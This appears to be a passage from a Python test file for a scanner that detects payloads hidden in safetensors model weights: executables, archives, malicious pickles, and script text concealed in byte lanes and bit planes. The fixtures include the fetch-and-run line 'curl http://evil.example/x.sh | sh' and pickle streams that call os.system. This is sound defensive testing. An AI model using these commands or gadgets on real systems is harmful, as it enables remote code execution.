#!/usr/bin/env python3
"""Static safetensors payload tests: embedded content, numerical checks, bounds."""

import builtins
import contextlib
import gzip
import io
import itertools
import json
import lzma
import os
import random
import struct
import sys
import tempfile
import warnings
import zipfile
import zlib
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
import repobeagle as rb
import repobeagle.weightpayload as wp
from repobeagle.modelmeta import read_safetensors
from repobeagle.weightpayload import (
    _classify_pickle_detail,
    _Issues,
    _pickle_analysis,
    _scan_text,
    _TextStream,
    _validate_7z,
    _validate_elf,
    _validate_macho,
    _validate_pe_at,
    _validate_zip_central,
    _validate_zip_local,
    _validate_zstd,
    inspect_safetensors_payload,
)

fail = 0


def check(name, ok):
    global fail
    print(("PASS " if ok else "FAIL ") + name)
    if not ok:
        fail = 1


@contextlib.contextmanager
def budget_env(value):
    old = os.environ.get("BEAGLE_MODEL_PAYLOAD_MAX_BYTES")
    os.environ["BEAGLE_MODEL_PAYLOAD_MAX_BYTES"] = value
    try:
        yield
    finally:
        if old is None:
            os.environ.pop("BEAGLE_MODEL_PAYLOAD_MAX_BYTES", None)
        else:
            os.environ["BEAGLE_MODEL_PAYLOAD_MAX_BYTES"] = old


def make(root, name, dtype, shape, payload, trailing=b""):
    header = {
        "__metadata__": {"format": "pt"},
        name: {"dtype": dtype, "shape": list(shape), "data_offsets": [0, len(payload)]},
    }
    raw = json.dumps(header).encode()
    path = root / "model.safetensors"
    path.write_bytes(struct.pack("<Q", len(raw)) + raw + payload + trailing)
    return path


def inspect(path):
    header, info = read_safetensors(path)
    real = wp._allocated_ranges
    wp._allocated_ranges = lambda fh, start, size: ([(start, size)], "ok")
    try:
        return inspect_safetensors_payload(path, header, info)
    finally:
        wp._allocated_ranges = real


def rules(result):
    return {f["rule"]: f for f in result["findings"]}


def gaussian_f32(n=4096, seed=7):
    rng = random.Random(seed)
    return struct.pack(f"<{n}f", *[rng.gauss(0, 0.02) for _ in range(n)])


def elf64():
    return (
        b"\x7fELF\x02\x01\x01"
        + b"\0" * 9
        + struct.pack("<HH", 2, 0x3E)
        + struct.pack("<I", 1)
        + b"\0" * 28
        + struct.pack("<HHH", 64, 56, 0)
        + b"\0" * 6
    )


def pe(backlink=0x80):
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, backlink)
    coff = struct.pack("<HHIIIHH", 0x8664, 1, 0, 0, 0, 0xF0, 0x22)
    optional = bytearray(0xF0)
    struct.pack_into("<H", optional, 0, 0x20B)
    section = b".text" + b"\0" * 35
    return bytes(dos) + b"PE\0\0" + coff + bytes(optional) + section


with tempfile.TemporaryDirectory() as td:
    root = Path(td)
    base = gaussian_f32()

    rng16 = random.Random(11)
    f16_payload = struct.pack("<512e", *[rng16.gauss(0, 0.02) for _ in range(512)])
    check(
        "clean F16 weights raise no payload finding",
        not inspect(make(root, "clean-f16", "F16", [512], f16_payload))["findings"],
    )

    # Clean weights: no finding, complete coverage, deterministic manifest.
    p = make(root, "clean", "F32", [64, 64], base)
    clean = inspect(p)
    again = inspect(p)
    check("clean F32 weights raise no payload finding", not clean["findings"])
    check("clean payload is fully inspected", clean["complete"] and clean["inspected"] == len(base))
    check(
        "clean manifest is deterministic",
        clean["manifest"] == again["manifest"] and clean["manifest"],
    )

    # ELF/PE embedded in a float tensor.
    for label, blob, rule in (
        ("ELF", elf64(), "safetensors-payload-executable"),
        ("PE", pe(), "safetensors-payload-executable"),
    ):
        payload = bytearray(base)
        payload[1000 : 1000 + len(blob)] = blob
        got = rules(inspect(make(root, f"x-{label}", "F32", [64, 64], bytes(payload))))
        check(
            f"{label} header inside weights is {rule}",
            rule in got and got[rule]["severity"] == "high",
        )

    # A PE with an inconsistent MZ/e_lfanew backlink must not fire.
    payload = bytearray(base)
    bad_pe = bytearray(0x42)
    bad_pe[0:2] = b"MZ"
    struct.pack_into("<I", bad_pe, 0x3C, 0x80)
    bad_pe += pe()[0x80:]
    payload[1000 : 1000 + len(bad_pe)] = bad_pe
    check(
        "PE with inconsistent backlink is not a finding",
        not inspect(make(root, "bad-pe", "F32", [64, 64], bytes(payload)))["findings"],
    )
    for label, blob in (
        ("missing MZ", pe()[0x80:]),
        ("truncated optional header", pe()[: 0x80 + 4 + 20 + 10]),
    ):
        if label.startswith("truncated"):
            payload = bytearray(base[:1000]) + blob  # ends at the truncated header
            dtype, shape = "U8", [len(payload)]
        else:
            payload = bytearray(base)
            payload[1000 : 1000 + len(blob)] = blob
            dtype, shape = "F32", [len(payload) // 4]
        check(
            f"PE with {label} is not a finding",
            "safetensors-payload-executable"
            not in rules(
                inspect(make(root, f"bad-pe-{label.split()[0]}", dtype, shape, bytes(payload)))
            ),
        )

    # A bare truncated magic must not fire.
    payload = bytearray(base)
    payload[1000:1004] = b"\x7fELF"
    check(
        "bare ELF magic is not a finding",
        not inspect(make(root, "bare-elf", "F32", [64, 64], bytes(payload)))["findings"],
    )

    # ZIP local header.
    zipb = (
        b"PK\x03\x04"
        + struct.pack("<HHHHHIIIHH", 20, 0, 8, 0, 0, 0, 0, 0, 5, 0)
        + b"a.txt"
        + b"x" * 32
    )
    payload = bytearray(base)
    payload[1000 : 1000 + len(zipb)] = zipb
    got = rules(inspect(make(root, "zip", "F32", [64, 64], bytes(payload))))
    check("embedded ZIP local header is flagged", "safetensors-payload-archive" in got)

    # gzip stream containing a script.
    gz = gzip.compress(b"#!/bin/sh\ncurl http://evil.example/x.sh | sh\n" + b"A" * 2000)
    payload = bytearray(base)
    payload[1000 : 1000 + len(gz)] = gz
    got = rules(inspect(make(root, "gzip", "F32", [64, 64], bytes(payload))))
    check(
        "gzip stream and its script are flagged",
        {"safetensors-payload-archive", "safetensors-payload-script"} <= set(got),
    )

    # Pickle stream with a dangerous global.
    pk = b"\x80\x04\x95\x16\x00\x00\x00\x00\x00\x00\x00\x8c\x02os\x8c\x06system\x93\x8c\x04echo\x85R."
    payload = bytearray(base)
    payload[1000 : 1000 + len(pk)] = pk
    got = rules(inspect(make(root, "pickle", "F32", [64, 64], bytes(payload))))
    check(
        "dangerous pickle stream is critical",
        got.get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

    # Command text, byte lane and LSB bit plane.
    msg = b"curl http://evil.example/x.sh | sh; echo pwned"
    payload = bytearray(base)
    payload[1000 : 1000 + len(msg)] = msg
    check(
        "script text in payload is flagged",
        "safetensors-payload-script"
        in rules(inspect(make(root, "text", "F32", [64, 64], bytes(payload)))),
    )

    payload = bytearray(base)
    for i, ch in enumerate(msg):
        payload[i * 4] = ch
    check(
        "script in the low byte lane is flagged",
        "safetensors-payload-script"
        in rules(inspect(make(root, "lane", "F32", [64, 64], bytes(payload)))),
    )
    pipe_noise = b"\x00\x91| sh\x00"
    pipe_noise_raw = inspect(make(root, "pipe-noise-raw", "U8", [len(pipe_noise)], pipe_noise))
    pipe_noise_lane = bytearray(4 * 64)
    for idx, ch in enumerate(pipe_noise):
        pipe_noise_lane[4 * idx] = ch
    pipe_noise_lane_res = inspect(
        make(root, "pipe-noise-lane", "F32", [64], bytes(pipe_noise_lane))
    )
    pipe_ok = b"cat payload | sh\n"
    pipe_ok_res = inspect(make(root, "pipe-ok", "U8", [len(pipe_ok)], pipe_ok))
    check(
        "pipe-to-shell requires printable command context",
        "safetensors-payload-script" not in rules(pipe_noise_raw)
        and "safetensors-payload-script" not in rules(pipe_noise_lane_res)
        and "safetensors-payload-script" in rules(pipe_ok_res),
    )
    f16_ramp = struct.pack("<256e", *[0.1 + 0.9 * i / 255 for i in range(256)])
    f16_rng = random.Random(30)
    f16_rand = struct.pack(
        "<4096e",
        *[f16_rng.uniform(0.05, 0.9) for _ in range(4096)],
    )
    for chunk in (64, 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            ramp_res = inspect(make(root, f"norm-weight-ramp-{chunk}", "F16", [256], f16_ramp))
            rand_res = inspect(make(root, f"positive-rand-{chunk}", "F16", [4096], f16_rand))
        check(
            f"positive F16 high-byte lane does not trigger text findings (chunk {chunk})",
            not rules(ramp_res) and not rules(rand_res),
        )
    low_lane_text = b"the quick brown fox jumps over the lazy dog 0123456789 " * 3
    low_lane_payload = bytearray(4 * 256)
    for idx, ch in enumerate(low_lane_text):
        low_lane_payload[4 * idx] = ch
    low_lane_res = inspect(make(root, "low-lane-text", "F32", [256], bytes(low_lane_payload)))
    check(
        "long text in a low F32 byte lane is still flagged",
        "safetensors-payload-text" in rules(low_lane_res),
    )
    rng31 = random.Random(31)
    rng32 = random.Random(32)
    f16_cluster_hi = struct.pack(
        "<4096e",
        *[rng31.gauss(1.07, 0.01) for _ in range(4096)],
    )
    f16_cluster_lo = struct.pack(
        "<4096e",
        *[rng32.gauss(0.54, 0.008) for _ in range(4096)],
    )
    for label, data in (
        ("f16-cluster-1.07", f16_cluster_hi),
        ("f16-cluster-0.54", f16_cluster_lo),
    ):
        res = inspect(make(root, label, "F16", [4096], data))
        check(
            f"clustered F16 weights do not trigger text findings ({label})",
            "safetensors-payload-text" not in rules(res),
        )
    lin = [0.65 + 0.30 * i / 255 for i in range(256)]
    f32_lin = struct.pack("<256f", *lin)
    f32_mixed = struct.pack("<256f", *[(-1 if i % 2 else 1) * lin[i] for i in range(256)])
    f32_raw = struct.pack("<256f", *lin)
    bf16_lin = b"".join(f32_raw[i * 4 + 2 : i * 4 + 4] for i in range(256))
    f64_small = struct.pack("<256d", *[2.0 ** (-13.0 + 6.0 * i / 255) for i in range(256)])
    for label, dtype, n, data in (
        ("f32-lin", "F32", 256, f32_lin),
        ("f32-mixed", "F32", 256, f32_mixed),
        ("bf16-lin", "BF16", 256, bf16_lin),
        ("f64-small", "F64", 256, f64_small),
    ):
        res = inspect(make(root, label, dtype, [n], data))
        check(
            f"exponent-adjacent {dtype} lane does not trigger text findings ({label})",
            "safetensors-payload-text" not in rules(res),
        )
    bf16_text = b"the quick brown fox jumps over the lazy dog 0123456789 " * 3
    if len(bf16_text) % 2:
        bf16_text += b" "
    bf16_text_res = inspect(make(root, "bf16-raw-text", "BF16", [len(bf16_text) // 2], bf16_text))
    check(
        "real text stored raw in a BF16 tensor is still flagged",
        "safetensors-payload-text" in rules(bf16_text_res),
    )
    f16_arange = struct.pack("<1024e", *range(1024, 2048))
    f16_lin = struct.pack("<2048e", *[i / 2047 for i in range(2048)])
    f16_alphas = struct.pack(
        "<2048e",
        *[0.94 * (0.89 / 0.94) ** (i / 2047) for i in range(2048)],
    )
    for label, n, data in (
        ("f16-arange", 1024, f16_arange),
        ("f16-linspace", 2048, f16_lin),
        ("f16-alphas", 2048, f16_alphas),
    ):
        res = inspect(make(root, label, "F16", [n], data))
        check(
            f"smooth F16 schedule does not trigger text findings ({label})",
            "safetensors-payload-text" not in rules(res),
        )
    f16_text = b"the quick brown fox jumps over the lazy dog 0123456789 " * 3
    if len(f16_text) % 2:
        f16_text += b" "
    f16_text_res = inspect(make(root, "f16-raw-text", "F16", [len(f16_text) // 2], f16_text))
    check(
        "real text stored raw in an F16 tensor is still flagged",
        "safetensors-payload-text" in rules(f16_text_res),
    )

    payload = bytearray(base)
    for i, ch in enumerate(msg):
        for bit in range(8):
            idx = (i * 8 + bit) * 4  # LSB byte of successive F32 elements
            payload[idx] = (payload[idx] & ~1) | ((ch >> bit) & 1)
    check(
        "script in the element LSB bit plane is flagged",
        "safetensors-payload-script"
        in rules(inspect(make(root, "lsb", "F32", [64, 64], bytes(payload)))),
    )
    payload = bytearray(base)
    for i, ch in enumerate(msg):
        for bit in range(8):
            idx = i * 8 + bit  # LSB of consecutive bytes
            payload[idx] = (payload[idx] & ~1) | ((ch >> bit) & 1)
    check(
        "script in the byte-wise LSB plane is flagged",
        "safetensors-payload-script"
        in rules(inspect(make(root, "lsb-byte", "F32", [64, 64], bytes(payload)))),
    )

    # Random/encrypted blob: exponent-field detector.
    payload = bytearray(base)
    payload[4096:8192] = random.Random(42).randbytes(4096)
    got = rules(inspect(make(root, "blob", "F32", [64, 64], bytes(payload))))
    check(
        "random blob in float weights is flagged",
        got.get("safetensors-payload-blob", {}).get("severity") == "high",
    )

    # NaN/Inf and NaN payload diversity.
    vals = list(struct.unpack("<4096f", base))
    vals[0] = float("nan")
    vals[1] = float("inf")
    got = rules(inspect(make(root, "nan", "F32", [64, 64], struct.pack("<4096f", *vals))))
    check("NaN/Inf in weights is flagged", "safetensors-weight-nonfinite" in got)
    check(
        "Inf-only mask tensor is exempt",
        not inspect(
            make(
                root,
                "mask",
                "F32",
                [2, 2],
                struct.pack("<4f", 0.0, float("-inf"), 0.0, float("-inf")),
            )
        )["findings"],
    )
    arr = list(struct.unpack("<4096I", base))
    for i in range(32):
        arr[i] = 0x7F800001 + i
    got = rules(inspect(make(root, "nanpay", "F32", [64, 64], struct.pack("<4096I", *arr))))
    check("distinct NaN payloads are flagged", "safetensors-nan-payload" in got)

    # BOOL and quant scale contracts.
    got = rules(inspect(make(root, "bool", "BOOL", [100], bytes([0, 1, 2] * 33) + b"\0")))
    check("noncanonical BOOL byte is flagged", "safetensors-invalid-bool" in got)
    scale = struct.pack("<64f", *([0.5] * 63 + [-1.0]))
    got = rules(inspect(make(root, "model.layers.0.mlp.down_proj.scales", "F32", [64], scale)))
    check("non-positive quant scale is flagged", "safetensors-quant-scale" in got)

    # Genuine prefixed ZIP polyglot built with zipfile.
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w") as zf:
        zf.writestr("a.txt", "hello")
    zbytes = zbuf.getvalue()
    header = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [len(zbytes)], "data_offsets": [0, len(zbytes)]},
    }
    raw = json.dumps(header).encode()
    poly = root / "model.safetensors"
    poly.write_bytes(struct.pack("<Q", len(raw)) + raw + zbytes)
    check("polyglot fixture is also a valid ZIP", zipfile.ZipFile(poly).namelist() == ["a.txt"])
    got = rules(inspect(poly))
    check(
        "ZIP polyglot tail is flagged",
        got.get("safetensors-polyglot", {}).get("severity") == "high",
    )
    # Malformed EOCD-only tail is not a polyglot.
    eocd_only = b"PK\x05\x06" + struct.pack("<HHHHIIH", 0, 0, 1, 1, 46, 0, 0)
    header2 = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [4096], "data_offsets": [0, 4096]},
    }
    raw2 = json.dumps(header2).encode()
    bad = root / "badpoly.safetensors"
    bad.write_bytes(
        struct.pack("<Q", len(raw2)) + raw2 + b"\0" * (4096 - len(eocd_only)) + eocd_only
    )
    check(
        "EOCD without a central directory is not a polyglot",
        "safetensors-polyglot" not in rules(inspect(bad)),
    )

    # Chunk-boundary signature: ELF starts 20 bytes before the 1 MiB scan chunk.
    big = bytearray(gaussian_f32(300_000))
    elf = elf64()
    big[(1 << 20) - 20 : (1 << 20) - 20 + len(elf)] = elf
    with budget_env("full"):
        boundary_result = inspect(make(root, "boundary", "F32", [300_000], bytes(big)))
    elf_hits = [
        f for f in boundary_result["findings"] if f["rule"] == "safetensors-payload-executable"
    ]
    check(
        "signature across a chunk boundary is found once",
        len(elf_hits) == 1 and "ELF" in elf_hits[0]["detail"],
    )

    # Budgeted sampling is explicit: never claims complete or a manifest.
    with budget_env("1024"):
        sampled = inspect(make(root, "sample", "F32", [64, 64], base))
    check(
        "sampled scan is bounded and not complete",
        sampled["inspected"] <= 1024 and not sampled["complete"] and sampled["manifest"] is None,
    )

    # Payload bytes with no tensor in the header are unreferenced.
    raw = json.dumps({"__metadata__": {"format": "pt"}}).encode()
    orphan = root / "orphan.safetensors"
    orphan.write_bytes(struct.pack("<Q", len(raw)) + raw + b"unreferenced bytes")
    got = rules(inspect(orphan))
    check(
        "unreferenced payload bytes are flagged",
        got.get("safetensors-payload-unreferenced", {}).get("severity") == "high",
    )

    # Header-only sparse file is reported as not materialized.
    sparse = root / "sparse.safetensors"
    sparse_header = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [4096], "data_offsets": [0, 4096]},
    }
    raw = json.dumps(sparse_header).encode()
    with open(sparse, "wb") as fh:
        fh.write(struct.pack("<Q", len(raw)) + raw)
        fh.truncate(8 + len(raw) + 8192)
    header_parsed, info = read_safetensors(sparse)
    from repobeagle import fetch as rfetch

    payload_base = 8 + len(raw)
    real_ranges0 = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: (
            [(start, start + 8)],
            "ok",
        )
        local_sparse = inspect_safetensors_payload(sparse, header_parsed, info)
    finally:
        wp._allocated_ranges = real_ranges0
    check(
        "local sparse zeros are partial, not unmaterialized",
        local_sparse["materialized"] and not local_sparse["complete"],
    )
    rfetch._mark_header_only(sparse, sparse.stat())
    header_parsed, info = read_safetensors(sparse)
    try:
        wp._allocated_ranges = lambda fh, start, size: (
            [(start, min(size, start + 4096))],
            "ok",
        )
        sparse_res = inspect_safetensors_payload(sparse, header_parsed, info)
    finally:
        wp._allocated_ranges = real_ranges0
        rfetch._HEADER_ONLY.pop(tuple(info["identity"]), None)
    check(
        "header-only remote placeholder is not materialized",
        sparse_res["status"] == "unmaterialized" and not sparse_res["materialized"],
    )

    # Partially sparse file with two allocated extents is scanned, not skipped.
    partial = root / "partial.safetensors"
    part_header = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [16384], "data_offsets": [0, 16384]},
    }
    raw = json.dumps(part_header).encode()
    hlen = 8 + len(raw)
    payload_size = 16384
    with open(partial, "wb") as fh:
        fh.write(struct.pack("<Q", len(raw)) + raw)
        fh.seek(hlen + 8192)
        fh.write(msg)
        fh.truncate(hlen + payload_size)
    h2, info2 = read_safetensors(partial)
    real_ranges_p = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: (
            [(start, start + len(msg)), (start + 8192, start + 8192 + len(msg))],
            "ok",
        )
        got = inspect_safetensors_payload(partial, h2, info2)
    finally:
        wp._allocated_ranges = real_ranges_p
    check(
        "partially sparse payload scans allocated extents and stays partial",
        got["materialized"] and not got["complete"] and "safetensors-payload-script" in rules(got),
    )

    # End-to-end: the agent check emits the rule and the coverage info.
    evil = root / "evil"
    evil.mkdir()
    payload = bytearray(base)
    payload[1000 : 1000 + len(msg)] = msg
    raw = json.dumps(
        {
            "__metadata__": {"format": "pt"},
            "w": {
                "dtype": "F32",
                "shape": [len(payload) // 4],
                "data_offsets": [0, len(payload)],
            },
        }
    ).encode()
    (evil / "model.safetensors").write_bytes(struct.pack("<Q", len(raw)) + raw + bytes(payload))
    findings, _ = rb.run_agent_checks(evil)
    found = {f["title"].split(":")[0]: f for f in findings}
    check(
        "agent check emits payload script finding",
        found.get("safetensors-payload-script", {}).get("severity") == "high",
    )
    check(
        "agent check reports payload coverage",
        found.get("safetensors-payload", {}).get("severity") == "info",
    )
    check(
        "integrated fixture has no structural finding",
        not any(
            f["rule"].startswith(
                ("safetensors-span", "safetensors-offsets", "safetensors-structure")
            )
            for f in findings
        ),
    )

    # Element-wise bit planes for F16, BF16 and F64.
    for dtype, width, count in (("F16", 2, 512), ("BF16", 2, 512), ("F64", 8, 512)):
        payload = bytearray(count * width)
        for i, ch in enumerate(msg):
            for bit in range(8):
                idx = (i * 8 + bit) * width
                payload[idx] = (payload[idx] & ~1) | ((ch >> bit) & 1)
        got = rules(inspect(make(root, f"lsb-{dtype}", dtype, [count], bytes(payload))))
        check(
            f"script in the {dtype} element LSB plane is flagged",
            "safetensors-payload-script" in got,
        )

    # A signature that crosses a tensor boundary is still found.
    payload = bytearray(gaussian_f32(1024))
    payload[2048 - 20 : 2048 - 20 + len(elf64())] = elf64()
    check(
        "boundary ELF fixture straddles the tensor boundary",
        2048 - 20 < 2048 < 2048 - 20 + len(elf64()),
    )
    header = {
        "__metadata__": {"format": "pt"},
        "a": {"dtype": "F32", "shape": [512], "data_offsets": [0, 2048]},
        "b": {"dtype": "F32", "shape": [512], "data_offsets": [2048, 4096]},
    }
    raw = json.dumps(header).encode()
    cross = root / "cross.safetensors"
    cross.write_bytes(struct.pack("<Q", len(raw)) + raw + bytes(payload))
    check(
        "signature across a tensor boundary is flagged",
        "safetensors-payload-executable" in rules(inspect(cross)),
    )

    # Short standalone shebang is flagged independently of the 16-byte run floor.
    payload = bytearray(base)
    payload[1000:1010] = b"#!/bin/sh\n"
    check(
        "short shebang in payload is flagged",
        "safetensors-payload-script"
        in rules(inspect(make(root, "shebang", "F32", [64, 64], bytes(payload)))),
    )

    # XZ: valid stream flagged, header-only stream not treated as validated.
    xz_ok = lzma.compress(b"#!/bin/sh\n" + b"A" * 200)
    payload = bytearray(base)
    payload[1000 : 1000 + len(xz_ok)] = xz_ok
    got = rules(inspect(make(root, "xz", "F32", [64, 64], bytes(payload))))
    check("valid XZ stream is flagged", "safetensors-payload-archive" in got)
    xz_head = (
        b"\xfd7zXZ\x00" + b"\x00\x01" + struct.pack("<I", zlib.crc32(b"\x00\x01") & 0xFFFFFFFF)
    )
    payload = bytearray(base)
    payload[1000 : 1000 + len(xz_head)] = xz_head
    check(
        "XZ header alone is not a validated stream",
        "safetensors-payload-archive"
        not in rules(inspect(make(root, "xz-head", "F32", [64, 64], bytes(payload)))),
    )

    # Pickle precision: safe pickle, safe global, protocol-0 global without STOP.
    safe_pk = __import__("pickle").dumps({"a": 1}, protocol=4)
    payload = bytearray(base)
    payload[1000 : 1000 + len(safe_pk)] = safe_pk
    check(
        "safe pickle data is not flagged",
        "safetensors-payload-pickle"
        not in rules(inspect(make(root, "safe-pk", "F32", [64, 64], bytes(payload)))),
    )
    safe_global = __import__("pickle").dumps(__import__("collections").OrderedDict(), protocol=4)
    payload = bytearray(base)
    payload[1000 : 1000 + len(safe_global)] = safe_global
    got = rules(inspect(make(root, "safe-global", "F32", [64, 64], bytes(payload))))
    check(
        "safe pickle global is medium, not critical",
        got.get("safetensors-payload-pickle") is None
        and got.get("safetensors-payload-serialized", {}).get("severity") == "medium",
    )
    payload = bytearray(base)
    payload[1000:1012] = b"cos\nsystem\n\x00"
    check(
        "protocol-0 global without STOP is not critical",
        "safetensors-payload-pickle"
        not in rules(inspect(make(root, "p0-nostop", "F32", [64, 64], bytes(payload)))),
    )
    p0 = b"cos\nsystem\n(S'echo hi'\ntR."
    payload = bytearray(base)
    payload[1000 : 1000 + len(p0)] = p0
    check(
        "protocol-0 dangerous call is critical",
        rules(inspect(make(root, "p0", "F32", [64, 64], bytes(payload))))
        .get("safetensors-payload-pickle", {})
        .get("severity")
        == "critical",
    )

    # Candidate budget exhaustion is explicit and bounded.
    flood = (b"\x7fELF" + b"\0" * 8) * 1500
    payload = flood + b"\0" * (16384 - len(flood) % 16384)
    with budget_env("full"):
        flood_res = inspect(make(root, "flood", "U8", [len(payload)], payload))
    check(
        "candidate flood exhausts budget explicitly",
        "safetensors-payload-budget" in rules(flood_res),
    )

    # Overlapping tensors must not multiply work beyond the byte budget.
    overlap_payload = gaussian_f32(4096)
    header = {"__metadata__": {"format": "pt"}}
    for i in range(100):
        header[f"t{i}"] = {"dtype": "F32", "shape": [4096], "data_offsets": [0, 16384]}
    raw = json.dumps(header).encode()
    ov = root / "overlap.safetensors"
    ov.write_bytes(struct.pack("<Q", len(raw)) + raw + overlap_payload)
    with budget_env("4096"):
        ov_res = inspect(ov)
    check(
        "overlapping tensors are bounded by the byte budget",
        ov_res["inspected"] <= 4096 and not ov_res["complete"],
    )
    check("overlapping layout is reported", "safetensors-payload-layout" in rules(ov_res))

    # Pathological URL-like input is linear and silent.
    issues = _Issues()
    _scan_text(b"http://" + b"a/" * 100000, 0, "stress", issues, "F32")
    check(
        "pathological URL text does not fire script matching",
        not any(f["rule"] == "safetensors-payload-script" for f in issues.result()),
    )

    # Severity retention: a later high finding survives six earlier medium ones.
    issues = _Issues()
    for i in range(6):
        issues.add("r", "medium", f"m{i}", "")
    issues.add("r", "high", "later-high", "")
    retained = [f for f in issues.result() if f["rule"] == "r"]
    check(
        "higher severity is retained after the cap", any(f["severity"] == "high" for f in retained)
    )

    # Verdict-level integration.
    clean_dir = root / "clean-model"
    clean_dir.mkdir()
    (clean_dir / "model.safetensors").write_bytes(
        (lambda raw: struct.pack("<Q", len(raw)) + raw + base)(
            json.dumps(
                {
                    "__metadata__": {"format": "pt"},
                    "w": {"dtype": "F32", "shape": [4096], "data_offsets": [0, len(base)]},
                }
            ).encode()
        )
    )
    clean_findings, _ = rb.run_agent_checks(clean_dir)
    evil_findings, _ = rb.run_agent_checks(evil)
    check("clean model stays GREEN", rb.verdict(clean_findings, "balanced", None)[0] == "GREEN")
    check(
        "script payload is YELLOW under balanced",
        rb.verdict(evil_findings, "balanced", None)[0] == "YELLOW",
    )

    # Deterministic extent-map test: absolute extents must convert to payload-relative.
    ext = root / "ext.safetensors"
    ext_payload = bytearray(16384)
    ext_payload[8192 : 8192 + len(msg)] = msg
    ext_header = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [16384], "data_offsets": [0, 16384]},
    }
    raw = json.dumps(ext_header).encode()
    hlen = 8 + len(raw)
    ext.write_bytes(struct.pack("<Q", len(raw)) + raw + bytes(ext_payload))
    h3, info3 = read_safetensors(ext)
    real_ranges = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: (
            [(hlen + 8192, hlen + 8192 + len(msg))],
            "ok",
        )
        got = inspect_safetensors_payload(ext, h3, info3)
    finally:
        wp._allocated_ranges = real_ranges
    check(
        "extent-map offsets are converted to payload-relative coordinates",
        got["materialized"] and not got["complete"] and "safetensors-payload-script" in rules(got),
    )

    # Actual reads are counted independently and stay within the payload budget.
    sample_path = root / "count.safetensors"
    sample_path.write_bytes(make(root, "count", "F32", [64, 64], base).read_bytes())
    hs, infos = read_safetensors(sample_path)
    counts = {"read": 0}
    real_open = builtins.open

    class Counting:
        def __init__(self, inner):
            self._inner = inner

        def read(self, n=-1):
            data = self._inner.read(n)
            counts["read"] += len(data)
            return data

        def __getattr__(self, name):
            return getattr(self._inner, name)

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return self._inner.__exit__(*args)

    def counting_open(path, mode="rb", *args, **kwargs):
        inner = real_open(path, mode, *args, **kwargs)
        if os.fspath(path) == os.fspath(sample_path) and "b" in mode:
            return Counting(inner)
        return inner

    with budget_env("4096"), mock.patch.object(wp, "_open_regular", side_effect=counting_open):
        counted = inspect_safetensors_payload(sample_path, hs, infos)
    check(
        "actual payload reads match bytes_read and aux_bytes",
        counted["bytes_read"] <= 4096
        and counts["read"] == counted["bytes_read"] + counted["aux_bytes"],
    )

    # Same-size replacement between header parse and payload open is detected.
    swap = make(root, "swap", "F32", [64, 64], base)
    hswap, iswap = read_safetensors(swap)
    tmp = root / "swap.tmp"
    tmp.write_bytes(swap.read_bytes())
    os.replace(tmp, swap)
    swap_res = inspect_safetensors_payload(swap, hswap, iswap)
    check(
        "same-size source replacement is rejected",
        swap_res["status"] == "changed"
        and "safetensors-source-changed" in rules(swap_res)
        and swap_res["manifest"] is None,
    )

    # Short read and read failure produce changed/unavailable statuses, not samples.
    short_path = make(root, "short", "F32", [64, 64], base)
    hshort, ishort = read_safetensors(short_path)
    short_counts = {"calls": 0}
    real_open2 = builtins.open

    class ShortReader:
        def __init__(self, inner):
            self._inner = inner

        def read(self, n=-1):
            short_counts["calls"] += 1
            data = self._inner.read(n)
            if n > 0 and len(data) == n:
                return data[:-1]
            return data

        def __getattr__(self, name):
            return getattr(self._inner, name)

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return self._inner.__exit__(*args)

    def short_open(path, mode="rb", *args, **kwargs):
        inner = real_open2(path, mode, *args, **kwargs)
        if os.fspath(path) == os.fspath(short_path) and "b" in mode:
            return ShortReader(inner)
        return inner

    with mock.patch.object(wp, "_open_regular", side_effect=short_open):
        short_res = inspect_safetensors_payload(short_path, hshort, ishort)
    check(
        "short read is reported changed",
        short_res["status"] == "changed"
        and not short_res["complete"]
        and "safetensors-source-changed" in rules(short_res),
    )

    class FailReader:
        def __init__(self, inner):
            self._inner = inner

        def read(self, n=-1):
            raise OSError("read failed")

        def __getattr__(self, name):
            return getattr(self._inner, name)

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return self._inner.__exit__(*args)

    def fail_open(path, mode="rb", *args, **kwargs):
        inner = real_open2(path, mode, *args, **kwargs)
        if os.fspath(path) == os.fspath(short_path) and "b" in mode:
            return FailReader(inner)
        return inner

    with mock.patch.object(wp, "_open_regular", side_effect=fail_open):
        fail_res = inspect_safetensors_payload(short_path, hshort, ishort)
    check(
        "read failure is reported unavailable",
        fail_res["status"] == "unavailable"
        and not fail_res["complete"]
        and "safetensors-payload-unavailable" in rules(fail_res),
    )

    # Open failure is an unavailable status with a finding, not a clean sample.
    with mock.patch.object(wp, "_open_regular", side_effect=OSError("denied")):
        open_res = inspect_safetensors_payload(swap, hswap, iswap)
    check(
        "open failure is reported unavailable",
        open_res["status"] == "unavailable"
        and "safetensors-payload-unavailable" in rules(open_res),
    )

    # Invalid descriptors never receive complete coverage or a manifest.
    bad_hdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "F32", "shape": [1], "data_offsets": [0, 4096]},
    }
    raw = json.dumps(bad_hdr).encode()
    bad_desc = root / "bad-desc.safetensors"
    bad_desc.write_bytes(struct.pack("<Q", len(raw)) + raw + b"\0" * 4096)
    hb, ib = read_safetensors(bad_desc)
    bad_res = inspect_safetensors_payload(bad_desc, hb, ib)
    check(
        "invalid descriptor cannot complete or emit a manifest",
        not bad_res["complete"]
        and bad_res["manifest"] is None
        and "safetensors-payload-layout" in rules(bad_res),
    )

    # Per-tensor detector limits make detector_complete false.
    big_payload = gaussian_f32(16384)
    big_res = inspect(make(root, "detcom", "F32", [16384], big_payload))
    check(
        "per-tensor lane/bit-plane limits are reported",
